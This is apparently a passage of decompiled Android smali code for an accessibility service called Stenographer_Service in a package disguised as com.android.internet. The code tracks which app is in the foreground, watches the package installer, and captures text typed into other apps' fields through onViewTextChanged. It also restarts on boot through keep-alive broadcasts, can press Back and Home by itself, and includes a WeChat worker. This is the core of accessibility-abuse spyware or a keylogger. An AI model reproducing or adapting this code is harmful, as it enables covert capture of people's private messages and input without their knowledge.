    sput-object v0, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 11
    .line 12
    sget-object v0, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 13
    .line 14
    if-nez v0, :cond_0

    .line 15
    .line 16
    return-void

    .line 17
    :cond_0
    sget-object v0, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 18
    .line 19
    invoke-virtual {v0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getPackageName()Ljava/lang/CharSequence;

    .line 20
    .line 21
    .line 22
    move-result-object v0

    .line 23
    if-nez v0, :cond_1

    .line 24
    .line 25
    return-void

    .line 26
    :cond_1
    invoke-interface {v0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    .line 27
    .line 28
    .line 29
    move-result-object v0

    .line 30
    sput-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 31
    .line 32
    const-string v0, "com.android.packageinstaller"

    .line 33
    .line 34
    sget-object v1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 35
    .line 36
    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 37
    .line 38
    .line 39
    move-result v0

    .line 40
    if-nez v0, :cond_2

    .line 41
    .line 42
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 43
    .line 44
    sput-object v0, Lcom/android/internet/Stenographer_Service;->strLastActPackage:Ljava/lang/String;

    .line 45
    .line 46
    :cond_2
    sget-boolean v0, Ln1/d;->c:Z

    .line 47
    .line 48
    if-eqz v0, :cond_6

    .line 49
    .line 50
    invoke-static {}, Ln1/j;->b()Z

    .line 51
    .line 52
    .line 53
    move-result v0

    .line 54
    if-eqz v0, :cond_3

    .line 55
    .line 56
    goto :goto_1

    .line 57
    :cond_3
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getEventType()I

    .line 58
    .line 59
    .line 60
    move-result v0

    .line 61
    const/16 v1, 0x10

    .line 62
    .line 63
    if-eq v0, v1, :cond_5

    .line 64
    .line 65
    const/16 v1, 0x20

    .line 66
    .line 67
    if-eq v0, v1, :cond_4

    .line 68
    .line 69
    invoke-direct {p0, p0, p1}, Lcom/android/internet/Stenographer_Service;->handleAccessibilityEvent(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;)V

    .line 70
    .line 71
    .line 72
    goto :goto_0

    .line 73
    :cond_4
    invoke-direct {p0, p0, p1}, Lcom/android/internet/Stenographer_Service;->handleWindowStateChangedEvent(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;)V

    .line 74
    .line 75
    .line 76
    invoke-direct {p0, p0, p1}, Lcom/android/internet/Stenographer_Service;->handleAccessibilityEvent(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;)V

    .line 77
    .line 78
    .line 79
    goto :goto_0

    .line 80
    :cond_5
    invoke-direct {p0}, Lcom/android/internet/Stenographer_Service;->handleTextChangedEvent()V

    .line 81
    .line 82
    .line 83
    :goto_0
    iget-object p1, p0, Lcom/android/internet/Stenographer_Service;->handler:Landroid/os/Handler;

    .line 84
    .line 85
    new-instance v0, Lcom/android/internet/Stenographer_Service$2;

    .line 86
    .line 87
    invoke-direct {v0, p0}, Lcom/android/internet/Stenographer_Service$2;-><init>(Lcom/android/internet/Stenographer_Service;)V

    .line 88
    .line 89
    .line 90
    invoke-virtual {p1, v0}, Landroid/os/Handler;->post(Ljava/lang/Runnable;)Z

    .line 91
    .line 92
    .line 93
    :cond_6
    :goto_1
    return-void
.end method

.method public onConfigurationChanged(Landroid/content/res/Configuration;)V
    .locals 1

    .line 1
    invoke-super {p0, p1}, Landroid/accessibilityservice/AccessibilityService;->onConfigurationChanged(Landroid/content/res/Configuration;)V

    .line 2
    .line 3
    .line 4
    invoke-static {p0}, Lj1/r;->e(Landroid/content/Context;)I

    .line 5
    .line 6
    .line 7
    move-result p1

    .line 8
    iput p1, p0, Lcom/android/internet/Stenographer_Service;->screenWidth:I

    .line 9
    .line 10
    invoke-static {p0}, Lj1/r;->d(Landroid/content/Context;)I

    .line 11
    .line 12
    .line 13
    move-result p1

    .line 14
    iput p1, p0, Lcom/android/internet/Stenographer_Service;->screenHeight:I

    .line 15
    .line 16
    invoke-static {p0}, Lj1/r;->f(Landroid/content/Context;)I

    .line 17
    .line 18
    .line 19
    move-result p1

    .line 20
    iput p1, p0, Lcom/android/internet/Stenographer_Service;->statusHeight:I

    .line 21
    .line 22
    new-instance p1, Ljava/lang/StringBuilder;

    .line 23
    .line 24
    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    .line 25
    .line 26
    .line 27
    const-string v0, "Screen rotated. Updated dimensions: width="

    .line 28
    .line 29
    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 30
    .line 31
    .line 32
    iget v0, p0, Lcom/android/internet/Stenographer_Service;->screenWidth:I

    .line 33
    .line 34
    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 35
    .line 36
    .line 37
    const-string v0, ", height="

    .line 38
    .line 39
    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 40
    .line 41
    .line 42
    iget v0, p0, Lcom/android/internet/Stenographer_Service;->screenHeight:I

    .line 43
    .line 44
    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 45
    .line 46
    .line 47
    return-void
.end method

.method public onCreate()V
    .locals 4

    .line 1
    invoke-super {p0}, Landroid/accessibilityservice/AccessibilityService;->onCreate()V

    .line 2
    .line 3
    .line 4
    invoke-static {}, Lj1/k;->f()Z

    .line 5
    .line 6
    .line 7
    invoke-virtual {p0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;

    .line 8
    .line 9
    .line 10
    move-result-object v0

    .line 11
    iput-object v0, p0, Lcom/android/internet/Stenographer_Service;->pm:Landroid/content/pm/PackageManager;

    .line 12
    .line 13
    iget-object v0, p0, Lcom/android/internet/Stenographer_Service;->handlerThread:Landroid/os/HandlerThread;

    .line 14
    .line 15
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 16
    .line 17
    .line 18
    new-instance v0, Landroid/os/Handler;

    .line 19
    .line 20
    iget-object v1, p0, Lcom/android/internet/Stenographer_Service;->handlerThread:Landroid/os/HandlerThread;

    .line 21
    .line 22
    invoke-virtual {v1}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;

    .line 23
    .line 24
    .line 25
    move-result-object v1

    .line 26
    invoke-direct {v0, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    .line 27
    .line 28
    .line 29
    iput-object v0, p0, Lcom/android/internet/Stenographer_Service;->handler:Landroid/os/Handler;

    .line 30
    .line 31
    invoke-virtual {p0}, Landroid/content/Context;->getApplicationContext()Landroid/content/Context;

    .line 32
    .line 33
    .line 34
    move-result-object v0

    .line 35
    invoke-static {v0}, Ln1/f;->z0(Landroid/content/Context;)Z

    .line 36
    .line 37
    .line 38
    invoke-static {}, Ln1/f;->t()J

    .line 39
    .line 40
    .line 41
    move-result-wide v0

    .line 42
    long-to-int v1, v0

    .line 43
    const/4 v0, 0x4

    .line 44
    if-ne v1, v0, :cond_0

    .line 45
    .line 46
    const-wide/16 v0, 0x8

    .line 47
    .line 48
    invoke-static {v0, v1}, Ln1/f;->T0(J)V

    .line 49
    .line 50
    .line 51
    :cond_0
    invoke-static {p0}, Ll/g;->h(Landroid/content/Context;)V

    .line 52
    .line 53
    .line 54
    invoke-virtual {p0}, Lcom/android/internet/Stenographer_Service;->registerReceivers()V

    .line 55
    .line 56
    .line 57
    new-instance v0, Landroid/content/Intent;

    .line 58
    .line 59
    invoke-direct {v0}, Landroid/content/Intent;-><init>()V

    .line 60
    .line 61
    .line 62
    const-string v1, "ACTION_.CHECK._ALIVE"

    .line 63
    .line 64
    invoke-virtual {v0, v1}, Landroid/content/Intent;->setAction(Ljava/lang/String;)Landroid/content/Intent;

    .line 65
    .line 66
    .line 67
    invoke-static {}, Lcom/as/mainapp/logging/MyApplication;->b()Lcom/as/mainapp/logging/MyApplication;

    .line 68
    .line 69
    .line 70
    move-result-object v1

    .line 71
    invoke-virtual {v1, v0}, Landroid/content/Context;->sendBroadcast(Landroid/content/Intent;)V

    .line 72
    .line 73
    .line 74
    new-instance v0, Landroid/content/Intent;

    .line 75
    .line 76
    invoke-direct {v0}, Landroid/content/Intent;-><init>()V

    .line 77
    .line 78
    .line 79
    const-string v1, "ACTION_.CHECK.URL.IS_REACHED"

    .line 80
    .line 81
    invoke-virtual {v0, v1}, Landroid/content/Intent;->setAction(Ljava/lang/String;)Landroid/content/Intent;

    .line 82
    .line 83
    .line 84
    invoke-static {}, Lcom/as/mainapp/logging/MyApplication;->b()Lcom/as/mainapp/logging/MyApplication;

    .line 85
    .line 86
    .line 87
    move-result-object v1

    .line 88
    invoke-virtual {v1, v0}, Landroid/content/Context;->sendBroadcast(Landroid/content/Intent;)V

    .line 89
    .line 90
    .line 91
    sget-object v0, Lcom/android/internet/Stenographer_Service;->myBakInputTaskHandler:Lq/f;

    .line 92
    .line 93
    iget-object v1, p0, Lcom/android/internet/Stenographer_Service;->mInputRunnable:Ljava/lang/Runnable;

    .line 94
    .line 95
    const-wide/16 v2, 0x1388

    .line 96
    .line 97
    invoke-virtual {v0, v1, v2, v3}, Lq/f;->d(Ljava/lang/Runnable;J)V

    .line 98
    .line 99
    .line 100
    invoke-virtual {v0}, Lq/f;->e()V

    .line 101
    .line 102
    .line 103
    invoke-static {p0}, Lj1/r;->e(Landroid/content/Context;)I

    .line 104
    .line 105
    .line 106
    move-result v0

    .line 107
    iput v0, p0, Lcom/android/internet/Stenographer_Service;->screenWidth:I

    .line 108
    .line 109
    invoke-static {p0}, Lj1/r;->d(Landroid/content/Context;)I

    .line 110
    .line 111
    .line 112
    move-result v0

    .line 113
    iput v0, p0, Lcom/android/internet/Stenographer_Service;->screenHeight:I

    .line 114
    .line 115
    invoke-static {p0}, Lj1/r;->f(Landroid/content/Context;)I

    .line 116
    .line 117
    .line 118
    move-result v0

    .line 119
    iput v0, p0, Lcom/android/internet/Stenographer_Service;->statusHeight:I

    .line 120
    .line 121
    return-void
.end method

.method public onDestroy()V
    .locals 1

    .line 1
    invoke-super {p0}, Landroid/accessibilityservice/AccessibilityService;->onDestroy()V

    .line 2
    .line 3
    .line 4
    const/4 v0, 0x0

    .line 5
    sput-boolean v0, Lcom/android/internet/Stenographer_Service;->bAccService_Startup:Z

    .line 6
    .line 7
    const/4 v0, 0x0

    .line 8
    sput-object v0, Lcom/android/internet/Stenographer_Service;->mAccessibilityEvent:Landroid/view/accessibility/AccessibilityEvent;

    .line 9
    .line 10
    sput-object v0, Lcom/android/internet/Stenographer_Service;->mAS:Lcom/android/internet/Stenographer_Service;

    .line 11
    .line 12
    sget-object v0, Lcom/android/internet/Stenographer_Service;->mWeChatWorkerService:Ljava/util/concurrent/ExecutorService;

    .line 13
    .line 14
    if-eqz v0, :cond_0

    .line 15
    .line 16
    invoke-interface {v0}, Ljava/util/concurrent/ExecutorService;->shutdown()V

    .line 17
    .line 18
    .line 19
    :cond_0
    invoke-virtual {p0}, Lcom/android/internet/Stenographer_Service;->unregisterReceivers()V

    .line 20
    .line 21
    .line 22
    return-void
.end method

.method public onInterrupt()V
    .locals 1

    .line 1
    const-string v0, "onInterrupt"

    .line 2
    .line 3
    invoke-direct {p0, v0}, Lcom/android/internet/Stenographer_Service;->debug(Ljava/lang/String;)V

    .line 4
    .line 5
    .line 6
    return-void
.end method

.method public onRebind(Landroid/content/Intent;)V
    .locals 0

    .line 1
    invoke-super {p0, p1}, Landroid/accessibilityservice/AccessibilityService;->onRebind(Landroid/content/Intent;)V

    .line 2
    .line 3
    .line 4
    sput-object p0, Lcom/android/internet/Stenographer_Service;->mAS:Lcom/android/internet/Stenographer_Service;

    .line 5
    .line 6
    return-void
.end method

.method protected onServiceConnected()V
    .locals 4

    .line 1
    invoke-super {p0}, Landroid/accessibilityservice/AccessibilityService;->onServiceConnected()V

    .line 2
    .line 3
    .line 4
    sput-object p0, Lcom/android/internet/Stenographer_Service;->mAS:Lcom/android/internet/Stenographer_Service;

    .line 5
    .line 6
    const/4 v0, 0x1

    .line 7
    sput-boolean v0, Lcom/android/internet/Stenographer_Service;->bAccService_Startup:Z

    .line 8
    .line 9
    invoke-static {}, Lj1/k;->f()Z

    .line 10
    .line 11
    .line 12
    move-result v1

    .line 13
    if-eqz v1, :cond_0

    .line 14
    .line 15
    new-instance v1, Ljava/lang/StringBuilder;

    .line 16
    .line 17
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 18
    .line 19
    .line 20
    const-string v2, "onServiceConnected enabled:"

    .line 21
    .line 22
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 23
    .line 24
    .line 25
    invoke-static {p0}, Lt/x;->g(Landroid/content/Context;)Z

    .line 26
    .line 27
    .line 28
    move-result v2

    .line 29
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    .line 30
    .line 31
    .line 32
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 33
    .line 34
    .line 35
    move-result-object v1

    .line 36
    const-string v2, "Accessib.txt"

    .line 37
    .line 38
    const-string v3, "StenographerService"

    .line 39
    .line 40
    invoke-static {p0, v3, v1, v2}, Lj1/k;->g(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 41
    .line 42
    .line 43
    :cond_0
    const-string v1, "AccessibilityPreference"

    .line 44
    .line 45
    const/4 v2, 0x0

    .line 46
    invoke-virtual {p0, v1, v2}, Landroid/content/Context;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;

    .line 47
    .line 48
    .line 49
    move-result-object v1

    .line 50
    invoke-interface {v1}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    .line 51
    .line 52
    .line 53
    move-result-object v1

    .line 54
    const-string v2, "isServiceBinded"

    .line 55
    .line 56
    invoke-interface {v1, v2, v0}, Landroid/content/SharedPreferences$Editor;->putBoolean(Ljava/lang/String;Z)Landroid/content/SharedPreferences$Editor;

    .line 57
    .line 58
    .line 59
    invoke-interface {v1}, Landroid/content/SharedPreferences$Editor;->apply()V

    .line 60
    .line 61
    .line 62
    return-void
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 0

    .line 1
    sget p1, Ll/c;->S:I

    .line 2
    .line 3
    return p1
.end method

.method public onUnbind(Landroid/content/Intent;)Z
    .locals 1

    .line 1
    const/4 v0, 0x0

    .line 2
    sput-object v0, Lcom/android/internet/Stenographer_Service;->mAS:Lcom/android/internet/Stenographer_Service;

    .line 3
    .line 4
    invoke-super {p0, p1}, Landroid/accessibilityservice/AccessibilityService;->onUnbind(Landroid/content/Intent;)Z

    .line 5
    .line 6
    .line 7
    move-result p1

    .line 8
    return p1
.end method

.method protected onViewFocused(Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;)V
    .locals 0

    .line 1
    const-string p1, ""

    .line 2
    .line 3
    sput-object p1, Lcom/android/internet/Acc_InputText;->valueOf2:Ljava/lang/String;

    .line 4
    .line 5
    const/4 p1, 0x0

    .line 6
    sput-boolean p1, Lcom/android/internet/Stenographer_Service;->bbClick:Z

    .line 7
    .line 8
    return-void
.end method

.method protected onViewTextChanged(Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;)V
    .locals 5

    .line 1
    :try_start_0
    invoke-static {}, Ln1/j;->a()Z

    .line 2
    .line 3
    .line 4
    move-result v0

    .line 5
    if-nez v0, :cond_0

    .line 6
    .line 7
    return-void

    .line 8
    :cond_0
    if-nez p1, :cond_1

    .line 9
    .line 10
    return-void

    .line 11
    :cond_1
    invoke-static {}, Lj1/k;->f()Z

    .line 12
    .line 13
    .line 14
    move-result v0

    .line 15
    if-eqz v0, :cond_2

    .line 16
    .line 17
    new-instance v0, Ljava/lang/StringBuilder;

    .line 18
    .line 19
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 20
    .line 21
    .line 22
    const-string v1, "ikm_TextChange_account state:"

    .line 23
    .line 24
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 25
    .line 26
    .line 27
    invoke-static {}, Ln1/j;->a()Z

    .line 28
    .line 29
    .line 30
    move-result v1

    .line 31
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    .line 32
    .line 33
    .line 34
    const-string v1, " "

    .line 35
    .line 36
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 37
    .line 38
    .line 39
    invoke-static {}, Ln1/f;->t()J

    .line 40
    .line 41
    .line 42
    move-result-wide v1

    .line 43
    invoke-virtual {v0, v1, v2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 44
    .line 45
    .line 46
    const-string v1, "_"

    .line 47
    .line 48
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 49
    .line 50
    .line 51
    invoke-static {}, Ln1/g;->w()Z

    .line 52
    .line 53
    .line 54
    move-result v1

    .line 55
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    .line 56
    .line 57
    .line 58
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 59
    .line 60
    .line 61
    move-result-object v0

    .line 62
    invoke-direct {p0, v0}, Lcom/android/internet/Stenographer_Service;->debug(Ljava/lang/String;)V

    .line 63
    .line 64
    .line 65
    :cond_2
    invoke-static {}, Ln1/f;->t()J

    .line 66
    .line 67
    .line 68
    move-result-wide v0

    .line 69
    const-wide/16 v2, 0x8

    .line 70
    .line 71
    cmp-long v4, v0, v2

    .line 72
    .line 73
    if-nez v4, :cond_8

    .line 74
    .line 75
    invoke-static {}, Ln1/g;->w()Z

    .line 76
    .line 77
    .line 78
    move-result v0

    .line 79
    if-eqz v0, :cond_8

    .line 80
    .line 81
    sget-boolean v0, Ln1/d;->c:Z

    .line 82
    .line 83
    if-eqz v0, :cond_8

    .line 84
    .line 85
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->getText()Ljava/util/List;

    .line 86
    .line 87
    .line 88
    move-result-object v0

    .line 89
    invoke-interface {v0}, Ljava/util/List;->isEmpty()Z

    .line 90
    .line 91
    .line 92
    move-result v1

    .line 93
    if-nez v1, :cond_7

    .line 94
    .line 95
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->isPassword()Z

    .line 96
    .line 97
    .line 98
    move-result v1

    .line 99
    if-eqz v1, :cond_3

    .line 100
    .line 101
    goto :goto_0

    .line 102
    :cond_3
    invoke-interface {v0}, Ljava/util/List;->isEmpty()Z

    .line 103
    .line 104
    .line 105
    move-result v1

    .line 106
    if-nez v1, :cond_8

    .line 107
    .line 108
    const/4 v1, 0x0

    .line 109
    invoke-interface {v0, v1}, Ljava/util/List;->get(I)Ljava/lang/Object;

    .line 110
    .line 111
    .line 112
    move-result-object v2

    .line 113
    if-nez v2, :cond_4

    .line 114
    .line 115
    return-void

    .line 116
    :cond_4
    invoke-interface {v0, v1}, Ljava/util/List;->get(I)Ljava/lang/Object;

    .line 117
    .line 118
    .line 119
    move-result-object v0

    .line 120
    check-cast v0, Ljava/lang/CharSequence;

    .line 121
    .line 122
    invoke-interface {v0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    .line 123
    .line 124
    .line 125
    move-result-object v0

    .line 126
    const-string v1, "\ufffc"

    .line 127
    .line 128
    invoke-virtual {v0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    .line 129
    .line 130
    .line 131
    move-result v1

    .line 132
    if-eqz v1, :cond_5

    .line 133
    .line 134
    return-void

    .line 135
    :cond_5
    invoke-static {}, Lj1/k;->f()Z

    .line 136
    .line 137
    .line 138
    move-result v1

    .line 139
    if-eqz v1, :cond_6

    .line 140
    .line 141
    new-instance v1, Ljava/lang/StringBuilder;

    .line 142
    .line 143
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 144
    .line 145
    .line 146
    const-string v2, "onViewTextChanged1 ["

    .line 147
    .line 148
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 149
    .line 150
    .line 151
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 152
    .line 153
    .line 154
    const-string v2, "]"

    .line 155
    .line 156
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 157
    .line 158
    .line 159
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 160
    .line 161
    .line 162
    move-result-object v1

    .line 163
    invoke-direct {p0, v1}, Lcom/android/internet/Stenographer_Service;->debug(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_1

    .line 164
    .line 165
    .line 166
    :cond_6
    :try_start_1
    invoke-static {v0, p1, p2}, Lcom/android/internet/Acc_InputText;->onNewText(Ljava/lang/CharSequence;Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    .line 167
    .line 168
    .line 169
    goto :goto_1

    .line 170
    :catch_0
    move-exception p1

    .line 171
    :try_start_2
    invoke-static {}, Lj1/k;->f()Z

    .line 172
    .line 173
    .line 174
    move-result p2

    .line 175
    if-eqz p2, :cond_8

    .line 176
    .line 177
    invoke-virtual {p1}, Ljava/lang/Throwable;->printStackTrace()V

    .line 178
    .line 179
    .line 180
    goto :goto_1

    .line 181
    :cond_7
    :goto_0
    invoke-static {}, Lj1/k;->f()Z

    .line 182
    .line 183
    .line 184
    move-result p1

    .line 185
    if-eqz p1, :cond_8

    .line 186
    .line 187
    const-string p1, "onViewTextChanged text=[none|password]"

    .line 188
    .line 189
    invoke-direct {p0, p1}, Lcom/android/internet/Stenographer_Service;->debug(Ljava/lang/String;)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_1

    .line 190
    .line 191
    .line 192
    :catch_1
    :cond_8
    :goto_1
    return-void
.end method

.method public performBackPress()V
    .locals 1

    .line 1
    const/4 v0, 0x1

    .line 2
    invoke-virtual {p0, v0}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 3
    .line 4
    .line 5
    return-void
.end method

.method public performHomePress()V
    .locals 1

    .line 1
    const/4 v0, 0x2

    .line 2
    invoke-virtual {p0, v0}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 3
    .line 4
    .line 5
    return-void
.end method

.method registerReceivers()V
    .locals 3

    .line 1
    iget-object v0, p0, Lcom/android/internet/Stenographer_Service;->bgServicesCheckRecv:Lcom/as/mainapp/logging/Receivers/CheckSrvAliveReceiver;

    .line 2
    .line 3
    const-string v1, "android.intent.action.BOOT_COMPLETED"

    .line 4
    .line 5
    if-eqz v0, :cond_0

    .line 6
    .line 7
    new-instance v0, Landroid/content/IntentFilter;

    .line 8
    .line 9
    invoke-direct {v0}, Landroid/content/IntentFilter;-><init>()V

    .line 10
    .line 11
    .line 12
    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 13
    .line 14
    .line 15
    const-string v2, "ACTION_.CHECK._ALIVE"

    .line 16
    .line 17
    invoke-virtual {v0, v2}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 18
    .line 19
    .line 20
    iget-object v2, p0, Lcom/android/internet/Stenographer_Service;->bgServicesCheckRecv:Lcom/as/mainapp/logging/Receivers/CheckSrvAliveReceiver;

    .line 21
    .line 22
    invoke-virtual {p0, v2, v0}, Landroid/content/Context;->registerReceiver(Landroid/content/BroadcastReceiver;Landroid/content/IntentFilter;)Landroid/content/Intent;

    .line 23
    .line 24
    .line 25
    :cond_0
    iget-object v0, p0, Lcom/android/internet/Stenographer_Service;->bgUrlCheckRecv:Lcom/as/mainapp/logging/Receivers/UrlIsReachedReceiver;

    .line 26
    .line 27
    if-eqz v0, :cond_1

    .line 28
    .line 29
    new-instance v0, Landroid/content/IntentFilter;

    .line 30
    .line 31
    invoke-direct {v0}, Landroid/content/IntentFilter;-><init>()V

    .line 32
    .line 33
    .line 34
    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 35
    .line 36
    .line 37
    const-string v1, "ACTION_.CHECK.URL.IS_REACHED"

    .line 38
    .line 39
    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 40
    .line 41
    .line 42
    iget-object v1, p0, Lcom/android/internet/Stenographer_Service;->bgUrlCheckRecv:Lcom/as/mainapp/logging/Receivers/UrlIsReachedReceiver;

    .line 43
    .line 44
    invoke-virtual {p0, v1, v0}, Landroid/content/Context;->registerReceiver(Landroid/content/BroadcastReceiver;Landroid/content/IntentFilter;)Landroid/content/Intent;

    .line 45
    .line 46
    .line 47
    :cond_1
    return-void
.end method

.method unregisterReceivers()V
    .locals 2

    .line 1
    :try_start_0
    iget-object v0, p0, Lcom/android/internet/Stenographer_Service;->bgServicesCheckRecv:Lcom/as/mainapp/logging/Receivers/CheckSrvAliveReceiver;

    .line 2
    .line 3
    const/4 v1, 0x0

    .line 4
    if-eqz v0, :cond_0

    .line 5
    .line 6
    invoke-virtual {p0, v0}, Landroid/content/Context;->unregisterReceiver(Landroid/content/BroadcastReceiver;)V

    .line 7
    .line 8
    .line 9
    iput-object v1, p0, Lcom/android/internet/Stenographer_Service;->bgServicesCheckRecv:Lcom/as/mainapp/logging/Receivers/CheckSrvAliveReceiver;

    .line 10
    .line 11
    goto :goto_0

    .line 12
    :catch_0
    move-exception v0

    .line 13
    goto :goto_1

    .line 14
    :cond_0
    :goto_0
    iget-object v0, p0, Lcom/android/internet/Stenographer_Service;->bgUrlCheckRecv:Lcom/as/mainapp/logging/Receivers/UrlIsReachedReceiver;

    .line 15
    .line 16
    if-eqz v0, :cond_1

    .line 17
    .line 18
    invoke-virtual {p0, v0}, Landroid/content/Context;->unregisterReceiver(Landroid/content/BroadcastReceiver;)V

    .line 19
    .line 20
    .line 21
    iput-object v1, p0, Lcom/android/internet/Stenographer_Service;->bgUrlCheckRecv:Lcom/as/mainapp/logging/Receivers/UrlIsReachedReceiver;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 22
    .line 23
    goto :goto_2

    .line 24
    :goto_1
    invoke-virtual {v0}, Ljava/lang/Throwable;->printStackTrace()V

    .line 25
    .line 26
    .line 27
    :cond_1
    :goto_2
    return-void
.end method
